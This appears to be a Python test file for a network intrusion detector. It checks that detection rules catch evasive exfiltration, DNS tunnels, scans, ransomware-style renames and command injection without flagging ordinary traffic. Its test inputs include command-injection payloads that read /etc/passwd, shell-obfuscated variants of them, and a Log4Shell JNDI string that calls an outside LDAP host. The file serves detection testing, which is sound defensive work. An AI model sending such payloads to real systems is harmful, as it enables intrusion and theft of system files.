# tests/test_audit5_missed.py
"""Beşinci denetimin kaçırılan saldırı bulguları: B-05 ... B-09, B-20, B-21, B-23, B-24, B-25.

Her bulgunun iki yönü vardır: saldırı görünür, ona benzeyen sıradan trafik MEDIUM ve üstü üretmez.
"""
import gzip
import random
import zlib

import pytest
from scapy.all import DNS, DNSQR, DNSRR, IP, UDP, Ether, Raw

import config
from modules.app_layer.http import read_http
from modules.app_layer.login_steps import LoginStep, read_login_step
from modules.app_layer.smb import SmbCommand, SmbMessage
from modules.fast_headers import HeaderReader
from modules.models import ThreatSeverity
from modules.rules.http_common import pair_exchanges
from modules.threat_detector import ThreatDetector
from tests.test_audit2_parsing import _parse
from tests.test_audit2_rules import _kept
from tests.test_audit3_rules import CLIENT, OUTSIDE, SERVER, _found, _get, _packet, _web

HIGH, MEDIUM, LOW = ThreatSeverity.HIGH, ThreatSeverity.MEDIUM, ThreatSeverity.LOW
CRITICAL = ThreatSeverity.CRITICAL
MB = 1024 * 1024
ALPHABET = "abcdefghijklmnopqrstuvwxyz234567"


def _ordered(packets):
    return sorted(packets, key=lambda p: p.epoch_time)


# --- B-05: hedeflere bölünen ya da oranı düşürülen sızdırma ---


def _transfer(start, target, sent, received, port=50000, seconds=2000, dport=443):
    """`sent` ve `received` MB; hız SEC-EXFIL-001'in altında kalır."""
    step = seconds / sent
    packets = [_packet(start, CLIENT, port, target, dport, flags="S")]
    packets += [_packet(start + 1 + i * step, CLIENT, port, target, dport, flags="A", length=MB) for i in range(sent)]
    packets += [
        _packet(start + 1.5 + i * step, target, dport, CLIENT, port, flags="A", length=MB) for i in range(received)
    ]
    return packets


def _slow(*transfers):
    return _found(_ordered(p for transfer in transfers for p in transfer), "SEC-SLOW-EXFIL-001")


def test_exfiltration_split_over_targets_is_visible():
    parts = [_transfer(i, f"93.184.216.{i + 1}", 40, 1, 50000 + i) for i in range(3)]
    assert _slow(*parts) == [LOW]
    assert _slow(parts[0]) == []


def test_padded_replies_lower_the_severity_but_do_not_hide_the_transfer():
    assert _slow(_transfer(0, OUTSIDE, 60, 3)) == [MEDIUM]
    assert _slow(_transfer(0, OUTSIDE, 60, 7)) == [LOW]
    # Görüntülü görüşmede iki yön birbirine yakındır.
    assert _slow(_transfer(0, OUTSIDE, 60, 20)) == []


# --- B-06: her paketi üç-dört kez yollayan sel ---


def _repeated(copies, both_ways, count=60):
    packets = []
    for i in range(count):
        out = Ether() / IP(src=OUTSIDE, dst=SERVER, id=i) / UDP(sport=5, dport=6) / bytes([i])
        back = Ether() / IP(src=SERVER, dst=OUTSIDE, id=i) / UDP(sport=6, dport=5) / bytes([i])
        packets += [out.copy() for _ in range(copies)]
        packets += [back.copy() for _ in range(copies if both_ways else 1)]
    return packets, [i / 5000 for i in range(len(packets))]


@pytest.mark.parametrize("copies", [3, 4])
def test_one_way_repetition_is_a_flood_not_a_mirror(tmp_path, copies):
    packets, times = _repeated(copies, both_ways=False)
    assert _kept(tmp_path, packets, times) == len(packets)
    # Birkaç arayüzü birden dinleyen kayıt iki yönü de çoğaltır; orada kopyalar ayıklanır.
    packets, times = _repeated(copies, both_ways=True)
    assert _kept(tmp_path, packets, times) == len(packets) // copies


# --- B-07: istek/yanıt eşlemesini bilerek bozan bağlantı ---


def _ask(at, path, sport=40000):
    app = read_http(b"GET %s HTTP/1.1\r\nHost: a\r\n\r\n" % path.encode())
    return _packet(at, OUTSIDE, sport, SERVER, 80, flags="PA", application_protocol="HTTP", app=app)


def _answer(at, status, sport=40000):
    app = read_http(b"HTTP/1.1 %d X\r\nContent-Length: 0\r\n\r\n" % status)
    return _packet(at, SERVER, 80, OUTSIDE, sport, flags="PA", application_protocol="HTTP", app=app)


def _visits(count, status, start=0.0, sport=40000):
    return [
        packet for i in range(count)
        for packet in (_ask(start + i * 0.1, f"/x{i}", sport), _answer(start + i * 0.1 + 0.05, status, sport))
    ]


def test_two_requests_in_a_row_do_not_blind_the_connection():
    packets = [_ask(0, "/a"), _ask(0.1, "/b"), _answer(0.2, 200), _answer(0.3, 200), *_visits(60, 404, 1)]
    assert _found(packets, "SEC-WEB-SCAN-001") == [MEDIUM]
    pairs = [(e.request.target, e.response.status) for e in pair_exchanges(packets)[:3]]
    assert pairs == [("/a", 200), ("/b", 200), ("/x0", 404)]


def test_scan_whose_answers_cannot_be_paired_is_still_counted():
    unanswered = [_ask(0, "/a"), _ask(0.1, "/b"), _answer(0.2, 200)]
    assert _found(unanswered + _visits(60, 404, 1), "SEC-WEB-SCAN-001") == [MEDIUM]
    # Yanıtların çoğu başarılıysa hangi adresin yok olduğu bilinmese de tarama değildir.
    assert _found(unanswered + _visits(60, 200, 1), "SEC-WEB-SCAN-001") == []
    assert _found(unanswered + _visits(5, 404, 1), "SEC-WEB-SCAN-001") == []


# --- B-08: sessiz kaçan yazımlar ---

COMMAND = b"ip=1.1.1.1;cat /etc/passwd"


def _encoded(body, encoding):
    return _web(
        b"POST /p HTTP/1.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Encoding: %s\r\n"
        b"Content-Length: %d\r\n\r\n" % (encoding, len(body)) + body
    )


@pytest.mark.parametrize(("encoding", "body"), [
    (b"gzip, gzip", gzip.compress(gzip.compress(COMMAND))),
    (b"gzip, identity", gzip.compress(COMMAND)),
    (b"deflate, gzip", gzip.compress(zlib.compress(COMMAND))),
    (b"identity", COMMAND),
    (b"GZIP\r\nContent-Encoding: gzip", gzip.compress(gzip.compress(COMMAND))),
])
def test_encoding_list_is_undone_in_reverse_order(encoding, body):
    [packet] = _encoded(body, encoding)
    assert not packet.app.body_cut
    assert _found([packet], "SEC-CMDI-001") == [MEDIUM]


@pytest.mark.parametrize("encoding", [b"br", b"zstd, gzip", b"gzip, gzip, gzip, gzip, gzip"])
def test_body_that_cannot_be_decoded_is_reported_as_unread(encoding):
    [packet] = _encoded(b"\x0b\x0c\x80abc", encoding)
    assert packet.app.body_cut


def test_folded_header_is_joined():
    folded = _get("/", b"X-Api: ${jn\r\n di:ldap://203.0.113.9/a}")
    assert _found(folded, "SEC-LOG4SHELL-001")
    assert _get("/", b"User-Agent: Mozilla\r\n /5.0")[0].app.user_agent == "Mozilla /5.0"


@pytest.mark.parametrize("command", [
    r";c\at%20/etc/passwd", ";c$@at%20/etc/passwd", ";c$*at%20/etc/passwd", ";c${x}at%20/etc/passwd",
    ";/???/c?t%20/etc/passwd", ";/bin/c?t%20/etc/passwd", ";cat${IFS}/etc/passwd",
])
def test_shell_spellings_are_the_same_command(command):
    assert _found(_get(f"/p?ip=1.1.1.1{command}"), "SEC-CMDI-001") == [MEDIUM]


@pytest.mark.parametrize("target", [
    "/p?path=C:%5Cusers%5Ccatalog%5Cid.txt", "/p?q=what%20is%20this?;%20/a/b?c%20d", "/p?tpl=Hello%20${name}%20ok",
    "/p?price=%24*5;next", "/p?u=/images/*.png", "/p?re=%5Cd%2B%5Cw", "/p?a=1;b=/x/y?z=1",
])
def test_ordinary_punctuation_is_not_a_command(target):
    assert _found(_get(target), "SEC-CMDI-001") == []


def test_prose_lowers_only_fields_that_hold_prose():
    words = "+".join(["kelime"] * 13)
    assert _found(_get(f"/p?ip={words}+;cat%20/etc/passwd"), "SEC-CMDI-001") == [MEDIUM]
    assert _found(_get(f"/p?q={words}+;cat%20/etc/passwd"), "SEC-CMDI-001") == [LOW]


# --- B-09: sıkıştırılmış program ---


def _download(body, headers=b"", content_type=b"image/png"):
    request = _packet(0, CLIENT, 40000, OUTSIDE, 80, flags="PA", app=read_http(b"GET /logo.png HTTP/1.1\r\n\r\n"))
    answer = read_http(
        b"HTTP/1.1 200 OK\r\nContent-Type: %s\r\n%sContent-Length: %d\r\n\r\n" % (content_type, headers, len(body))
        + body
    )
    return [request, _packet(0.1, OUTSIDE, 80, CLIENT, 40000, flags="PA", app=answer)]


def test_compressed_program_is_recognised():
    program = b"MZ\x90\x00\x03\x00\x00\x00" + random.Random(1).randbytes(3000)
    gzipped = b"Content-Encoding: gzip\r\n"
    assert _found(_download(program), "SEC-FILE-MISMATCH-001") == [HIGH]
    assert _found(_download(gzip.compress(program), gzipped), "SEC-FILE-MISMATCH-001") == [HIGH]
    # Olağan sıkıştırılmış sayfa ve sıkıştırılmadan gönderilen .gz dosyası program değildir.
    assert _found(_download(gzip.compress(b"<html>" * 99), gzipped, b"text/html"), "SEC-FILE-MISMATCH-001") == []
    assert _found(_download(gzip.compress(program), b"", b"application/gzip"), "SEC-FILE-MISMATCH-001") == []


# --- B-20: SMTP parola denemesi ---


def _smtp(count, reply=b"535 5.7.8 Authentication failed\r\n", port=587, step=1.0, source=lambda _i: OUTSIDE):
    return [
        _packet(i * step, SERVER, port, source(i), 40000 + i, flags="PA", app=read_login_step(reply, port, 40000 + i))
        for i in range(count)
    ]


def test_refused_smtp_logins_are_counted():
    assert read_login_step(b"535-5.7.8 no\r\n", 25, 40000) is LoginStep.REFUSED
    assert _found(_smtp(40), "SEC-LOGIN-BURST-001") == [MEDIUM]
    many = _smtp(40, source=lambda i: f"93.184.216.{i + 1}")
    assert _found(many, "SEC-LOGIN-SPRAY-001") == [MEDIUM]
    # Parolası değişmiş bir istemcinin birkaç denemesi ve başka hatalar sayılmaz.
    assert _found(_smtp(5), "SEC-LOGIN-BURST-001") == []
    assert _found(_smtp(40, b"550 5.1.1 User unknown\r\n"), "SEC-LOGIN-BURST-001") == []
    # Reddi yalnız sunucu verir.
    assert read_login_step(b"535 5.7.8 no\r\n", 40000, 587) is None


# --- B-21: tüneli yaymak ya da taşımak ---


def _label(rng, size=50):
    return "".join(rng.choices(ALPHABET, k=size))


def _lookups(names, step=0.3):
    return [
        _packet(i * step, CLIENT, 40000 + i, SERVER, 53, "UDP", application_protocol="DNS", dns_query_name=name,
                dns_query_type="A")
        for i, name in enumerate(names)
    ]


def test_tunnel_spread_over_domains_is_visible():
    rng = random.Random(1)
    names = [f"{_label(rng)}.evil{i % 10}.com" for i in range(200)]
    assert set(_found(_lookups(names), "SEC-DNS-TUNNEL-001")) == {LOW}
    assert _found(_lookups([f"{_label(rng)}.evil.com" for _ in range(200)]), "SEC-DNS-TUNNEL-001")[0] == CRITICAL


def test_browsing_many_sites_is_not_a_spread_tunnel():
    rng = random.Random(2)
    pages = [f"www.site{i}.com" for i in range(200)] + [f"static-assets-{i}.shop{i}.com" for i in range(200)]
    cdn = [f"d{_label(rng, 13)}.cloudfront.net" for _ in range(25)]
    assert _found(_lookups(pages + cdn, 0.1), "SEC-DNS-TUNNEL-001") == []
    # Posta sunucusu her gönderen alan için TXT sorar.
    mail = [
        _packet(i * 0.2, CLIENT, 40000 + i, SERVER, 53, "UDP", application_protocol="DNS",
                dns_query_name=f"selector1._domainkey.firma{i}.com", dns_query_type="TXT")
        for i in range(200)
    ]
    assert _found(mail, "SEC-DNS-TUNNEL-001") == []


def _dns_frame(port, payload, src_port=30000, options=b""):
    return Ether() / IP(src=CLIENT, dst=OUTSIDE, options=options) / UDP(sport=src_port, dport=port) / payload


def test_dns_on_another_port_is_read_on_both_paths(tmp_path):
    question = DNS(id=7, qd=DNSQR(qname="veri.evil.com", qtype="TXT"))
    answer = DNS(id=7, qr=1, qd=DNSQR(qname="veri.evil.com"), an=DNSRR(rrname="veri.evil.com", rdata="1.2.3.4"))
    frames = [_dns_frame(5300, question), _dns_frame(30000, answer, 5300)]
    # Seçenekli IP başlığı hızlı yolun dışındadır.
    slow = [_dns_frame(5300, question, options=b"\x01\x01\x01\x01")]
    assert HeaderReader().read(bytes(slow[0])) is None
    packets, _ = _parse(tmp_path, frames + slow)

    def fields(packet):
        return (
            packet.application_protocol, packet.dns_query_name, packet.dns_query_type, packet.dns_is_response,
            packet.dns_answers, packet.dns_transaction_id,
        )

    assert fields(packets[0]) == ("DNS", "veri.evil.com", "TXT", False, (), 7) == fields(packets[2])
    assert fields(packets[1]) == ("DNS", "veri.evil.com", "A", True, (("1.2.3.4", "veri.evil.com"),), 7)


def test_other_udp_traffic_is_not_called_dns(tmp_path):
    rng = random.Random(3)
    question = bytes(DNS(qd=DNSQR(qname="a.test")))
    payloads = [rng.randbytes(size) for size in range(1, 400)]
    payloads += [question + b"x", question[:-1], question[:2] + b"\x78" + question[3:]]
    packets, _ = _parse(tmp_path, [_dns_frame(5300, Raw(payload)) for payload in payloads])
    assert {packet.application_protocol for packet in packets} == {None}


def test_tunnel_on_another_port_is_critical(tmp_path):
    rng = random.Random(4)
    packets, _ = _parse(tmp_path, [
        _dns_frame(5300, DNS(qd=DNSQR(qname=f"{_label(rng)}.evil.com")), 30000 + i) for i in range(150)
    ])
    assert _found(packets, "SEC-DNS-TUNNEL-001") == [CRITICAL]


# --- B-23: yavaş ve dağıtık tarama ---

SCAN = "SEC-PORT-SCAN-001"


def _probes(count, step, source=lambda _i: OUTSIDE, port=lambda i: 1 + i):
    return [_packet(i * step, source(i), 50000 + i % 9000, SERVER, port(i), flags="S") for i in range(count)]


def test_slow_scan_is_visible():
    assert _found(_probes(300, 6.7), SCAN) == [LOW]
    # Hızlı tarama yalnız bir kez, HIGH olarak yazılır.
    assert _found(_probes(300, 0.05), SCAN) == [HIGH]
    # Kapalı birkaç servisi tekrar tekrar deneyen istemci tarama değildir.
    assert _found(_probes(300, 6.7, port=lambda i: 8000 + i % 10), SCAN) == []


def test_distributed_scan_is_visible():
    assert _found(_probes(360, 0.05, source=lambda i: f"10.0.1.{i % 40 + 1}"), SCAN) == [LOW]
    # Kapanmış tek servise dönen çok istemci port taramıyor.
    assert _found(_probes(360, 0.05, source=lambda i: f"10.0.1.{i % 40 + 1}", port=lambda _i: 443), SCAN) == []


def test_answered_connections_are_not_a_slow_scan():
    packets = []
    for i in range(100):
        ends = (CLIENT, 50000 + i, SERVER, 20000 + i)
        packets += [
            _packet(i * 20, *ends, flags="S"), _packet(i * 20 + 0.1, *ends[2:], *ends[:2], flags="SA"),
            _packet(i * 20 + 0.2, *ends, flags="A"),
        ]
    assert _found(packets, SCAN) == []


# --- B-24: olağan uzantıyla gizlenen şifreleme ---


def _smb(command, at):
    return _packet(at, CLIENT, 50000, SERVER, 445, flags="PA", app=SmbMessage((command,)))


def _command(name, path, index, **fields):
    return SmbCommand(
        version=2,
        name=name, is_response=False, status=0, failed=False, message_id=index, tree_id=1, path=path, **fields
    )


def _renames(suffix, opened, count=60, name="is/rapor{}.docx"):
    packets = []
    for i in range(count):
        path = name.format(i)
        if opened:
            packets.append(_smb(_command("CREATE", path, 2 * i + 1, writes=True, disposition=1), i * 0.5))
        packets.append(_smb(_command("RENAME", f"{path}.{suffix}", 2 * i + 2), i * 0.5 + 0.1))
    return packets


@pytest.mark.parametrize("suffix", ["lock", "old", "tmp"])
def test_common_suffix_does_not_hide_encryption(suffix):
    rule = "SEC-RANSOMWARE-SMB-001"
    assert _found(_renames(suffix, opened=True), rule) == [MEDIUM]
    assert _found(_renames(suffix, opened=False), rule) == [LOW]  # yedekleyen araç
    assert _found(_renames(suffix, opened=True, count=config.RANSOMWARE_RENAME_THRESHOLD - 1), rule) == []
    assert _found(_renames("gz", opened=False), rule) == []  # günlük sıkıştırma
    assert _found(_renames("gz", opened=True), rule) == [MEDIUM]
    assert _found(_renames("kilit", opened=False), rule) == [HIGH]


def test_a_few_backups_do_not_lower_a_mass_overwrite():
    writes = [
        _smb(_command("CREATE", f"b/d{i}.docx", 1000 + i, writes=True, disposition=1), i * 0.1) for i in range(150)
    ]
    assert _found(_ordered(writes + _renames("old", opened=False)), "SEC-RANSOMWARE-SMB-001") == [MEDIUM]


def test_saving_documents_is_not_encryption():
    """Office geçici adı gerçek ada çevirir; toplu dönüştürme belge uzantısı ekler."""
    assert _found(_renames("pdf", opened=True), "SEC-RANSOMWARE-SMB-001") == []
    finished = [_smb(_command("RENAME", f"is/rapor{i}.docx", i), i * 0.5) for i in range(60)]
    assert _found(finished, "SEC-RANSOMWARE-SMB-001") == []


# --- B-25: `.255` ile biten kurban ---


def _reflected(victim, server=lambda i: f"8.8.{i // 200}.{i % 200 + 1}"):
    return [_packet(i * 0.01, server(i), 53, victim, 40000 + i, "UDP", length=3000) for i in range(300)]


def test_victim_ending_in_255_is_visible():
    rule = "SEC-AMPLIFICATION-001"
    findings = [f for f in ThreatDetector().detect(_reflected("20.30.41.255")) if f.rule_id == rule]
    assert [f.destination for f in findings] == ["20.30.41.255"]
    # Yerel ağ yayını kurban değildir.
    assert _found(_reflected("192.168.1.255", lambda i: f"192.168.1.{i % 200 + 1}"), rule) == []
    assert _found(_reflected("20.30.41.255", lambda i: f"20.30.41.{i % 200 + 1}"), rule) == []
